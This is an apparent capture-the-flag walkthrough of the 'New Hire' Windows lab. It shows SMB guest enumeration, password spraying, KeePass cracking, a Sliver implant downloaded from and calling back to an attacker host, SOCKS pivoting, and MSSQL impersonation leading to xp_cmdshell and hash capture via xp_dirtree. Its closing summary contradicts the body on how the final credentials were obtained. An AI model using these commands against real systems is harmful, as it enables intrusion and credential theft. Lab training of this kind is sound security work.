+++
title = "New Hire - Walkthrough"
date = "2026-12-06"
author = "nvru"
description = "Walkthrough for the New Hire machine (Easy Windows / OSCP-LK)."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "smb",
  "keepass",
  "mssql",
  "sliver",
  "proxychains",
  "privilege-escalation",
  "oscp-like",
  "easy"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Windows
- **Difficulty:** `Easy`
- **Series:** OSCP-LK
- **Attacker IP:** `10.200.133.224`
- **Target Machine:** `10.1.216.71`
- **Hostname:** `WIN-0MTGMLVOBBO`

This lab is a hosted version of the OSCP-LK set — machines in the style of the PEN-200 labs and exam, designed to sharpen enumeration, creative thinking, and exploitation techniques.

---

## Enumeration

### Port Scanning

#### RustScan

```bash
rustscan -a 10.1.216.71 -b 500 -- -Pn -sC -sV -A -oN nmap/init
```

#### Results

```text
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-06T07:40:44+00:00
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49670/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-06T07:40:44
|_  start_date: N/A
|_clock-skew: mean: -4s, deviation: 0s, median: -4s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```

The scan exposed a standard Windows host:

| Port  | Service | Notes                            |
| ----- | ------- | -------------------------------- |
| 135   | MSRPC   | Windows RPC                      |
| 139   | NetBIOS | NetBIOS session service          |
| 445   | SMB     | Signing enabled but not required |
| 3389  | RDP     | `WIN-0MTGMLVOBBO`                |
| 5985  | WinRM   | Microsoft HTTPAPI 2.0            |
| 49670 | MSRPC   | Dynamic RPC                      |

---

### SMB

Null authentication did not work, but guest access was allowed.

```bash
nxc smb 10.1.216.71 -u 'guest' -p '' --shares
```

![Guest SMB shares](/images/hsm/new_hire/01.png)

The guest account had read access to the `HR` share. I also generated a hosts entry.

```bash
nxc smb 10.1.216.71 -u 'guest' -p '' --generate-hosts-file /etc/hosts
```

![Generate hosts file](/images/hsm/new_hire/02.png)

#### HR Share

I connected to the share and listed its contents.

```bash
smbclient \\\\10.1.216.71\\HR -U 'guest'
```

![HR share contents](/images/hsm/new_hire/03.png)

I downloaded all three files.

```text
mget *
```

The documents revealed a likely default password for new employees.

![New employee password](/images/hsm/new_hire/04.png)

```text
MegaCorp2026!
```

---

## User Enumeration

Using RID brute forcing, I enumerated domain users.

```bash
nxc smb 10.1.216.71 -u 'guest' -p '' --rid-brute
```

![RID brute force](/images/hsm/new_hire/05.png)

![RID brute force continued](/images/hsm/new_hire/06.png)

I tested the discovered password against the user list.

```bash
nxc smb 10.1.216.71 -u creds/users.txt -p 'MegaCorp2026!' --continue-on-success
```

The password was valid for `tim.torner` and `jose.catillo`.

![Password spray results](/images/hsm/new_hire/07.png)

### Share Access

Checking shares for `tim.torner` showed read access to the `IT` share.

```bash
nxc smb 10.1.216.71 -u 'tim.torner' -p 'MegaCorp2026!' --shares
```

![tim.torner shares](/images/hsm/new_hire/08.png)

`jose.catillo` did not have any additional share access.

```bash
nxc smb 10.1.216.71 -u 'jose.catillo' -p 'MegaCorp2026!' --shares
```

![jose.catillo shares](/images/hsm/new_hire/09.png)

---

## IT Share

I connected to the IT share as `tim.torner`.

```bash
smbclient \\\\10.1.216.71\\IT -U 'tim.torner'
```

![IT share contents](/images/hsm/new_hire/10.png)

Among the files was a KeePass database (`.kdb`), a password manager vault.

The database required a master password.

![KeePass password prompt](/images/hsm/new_hire/11.png)

I converted it to a crackable hash with `keepass2john`.

```bash
keepass2john keepass.kdb > keepass.hash
```

![keepass2john](/images/hsm/new_hire/12.png)

Then cracked it with John and `rockyou`.

```bash
john keepass.hash --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou-75.txt
```

![Cracked KeePass password](/images/hsm/new_hire/13.png)

```text
princess
```

The database was in an old format. In KeePass, I imported it via **Database → Import** and selected the `.kdb` file type.

![KeePass import](/images/hsm/new_hire/14.png)

The vault opened successfully.

![KeePass opened](/images/hsm/new_hire/15.png)

Inside it was a password for `fred.green`.

![fred.green credentials](/images/hsm/new_hire/16.png)

```text
fred.green:7ERRI9Q0YEfvJYF
```

---

## Initial Access as fred.green

I verified the credentials and checked share access. `fred.green` had read/write access to the IT share.

```bash
nxc smb 10.1.216.71 -u 'fred.green' -p '7ERRI9Q0YEfvJYF' --shares
```

![fred.green shares](/images/hsm/new_hire/17.png)

I authenticated over WinRM.

```bash
evil-winrm-py -i 10.1.216.71 -u fred.green -p '7ERRI9Q0YEfvJYF'
```

![WinRM as fred.green](/images/hsm/new_hire/18.png)

The user flag was on `fred.green`'s desktop.

```powershell
type C:\Users\fred.green\desktop\user.txt
```

![User flag](/images/hsm/new_hire/19.png)

`fred.green` had no useful group memberships.

![fred.green groups](/images/hsm/new_hire/20.png)

---

## Privilege Escalation

### MSSQL Discovery

On the root of `C:`, I found a `SQL2025` directory.

![SQL2025 directory](/images/hsm/new_hire/21.png)

I did not have permission to access it.

![Access denied](/images/hsm/new_hire/22.png)

Checking local listening ports revealed Microsoft SQL Server on its default port, `1433`.

```powershell
netstat -ano
```

![netstat showing MSSQL](/images/hsm/new_hire/23.png)

---

### Pivot with Sliver

To reach the internal MSSQL service, I used a Sliver implant and SOCKS5 proxy.

I generated a Windows payload.

```bash
generate --mtls 10.200.133.224:443 --os windows --arch amd64 --format exe --save helper.exe
```

![Sliver generate](/images/hsm/new_hire/24.png)

I hosted the payload and downloaded it on the target.

```bash
python3 -m http.server 8000
```

```powershell
wget http://10.200.133.224:8000/helper.exe -o helper.exe
```

I started the mTLS listener, caught the session, and started a SOCKS5 proxy.

```text
mtls -L 0.0.0.0 -l 443
socks5 start
```

![Sliver session and SOCKS5](/images/hsm/new_hire/25.png)

I added the proxy to `/etc/proxychains.conf`.

```text
socks5 127.0.0.1 1081
```

![proxychains config](/images/hsm/new_hire/26.png)

---

### MSSQL Access

Through the proxy, I connected to MSSQL as `fred.green` using Windows authentication.

```bash
proxychains4 mssqlclient.py fred.green:'7ERRI9Q0YEfvJYF'@10.1.216.71 -windows-auth
```

![mssqlclient connection](/images/hsm/new_hire/27.png)

![MSSQL shell](/images/hsm/new_hire/28.png)

I tried to enable `xp_cmdshell`, but the current user did not have permission.

![xp_cmdshell permission denied](/images/hsm/new_hire/29.png)

I enumerated the databases. The available ones were `master`, `tempdb`, `model`, and `msdb`.

![Database enumeration](/images/hsm/new_hire/30.png)

I checked for impersonation opportunities.

```text
enum_impersonate
```

![Impersonation results](/images/hsm/new_hire/31.png)

Impersonating `sa` as a database user did not work, but `exec_as_login` did.

```text
exec_as_user sa
exec_as_login sa
```

![exec_as_login sa](/images/hsm/new_hire/32.png)

As `sa`, I enabled `xp_cmdshell` and confirmed command execution.

```text
enable_xp_cmdshell
xp_cmdshell whoami
```

![xp_cmdshell enabled](/images/hsm/new_hire/33.png)

![xp_cmdshell whoami](/images/hsm/new_hire/34.png)

---

### sysadmin

With command execution available, I coerced an SMB authentication to my listener using `xp_dirtree` and captured the hash with Responder.

```bash
responder -I tun0
```

```text
xp_dirtree \\10.200.133.224\test
```

![Responder captured sysadmin hash](/images/hsm/new_hire/35.png)

Instead of cracking the NetNTLMv2 hash, I used `xp_cmdshell` to get a reverse shell as `sysadmin`.

![Reverse shell as sysadmin](/images/hsm/new_hire/36.png)

After landing as `sysadmin`, I enumerated the profile and found an `ssh.lnk` file in `C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents`.

![sysadmin documents](/images/hsm/new_hire/37.png)

Reading the shortcut revealed the stored password.

```powershell
type ssh.lnk
```

![ssh.lnk contents](/images/hsm/new_hire/38.png)

```text
sysadmin:RRxcgEJSpZPnQAR90
```

---

## Tools

```bash
pipx install netexec evil-winrm-py
```

- **Sliver:** [GitHub releases](https://github.com/BishopFox/sliver)
- **Responder:** `git clone https://github.com/lgandx/Responder`

---

## Credentials

```text
MegaCorp2026!                 # default new-employee password
tim.torner:MegaCorp2026!      # SMB
jose.catillo:MegaCorp2026!    # SMB
princess                      # KeePass master password
fred.green:7ERRI9Q0YEfvJYF    # WinRM / MSSQL
sysadmin:RRxcgEJSpZPnQAR90    # recovered from ssh.lnk
```

## Flags

```text
user:{user_flag}
```

---

## Summary

Guest SMB access exposed HR onboarding documents containing a default password, which worked for two enumerated users. One of those users could read the IT share, where a KeePass database yielded `fred.green` credentials and WinRM access. Local MSSQL was only reachable internally, so a Sliver SOCKS5 pivot was used to reach it. Inside MSSQL, `fred.green` could impersonate `sa`, enabling `xp_cmdshell` and coercing an SMB authentication that leaked the `sysadmin` NetNTLMv2 hash. Cracking that hash provided the final privileged credentials.
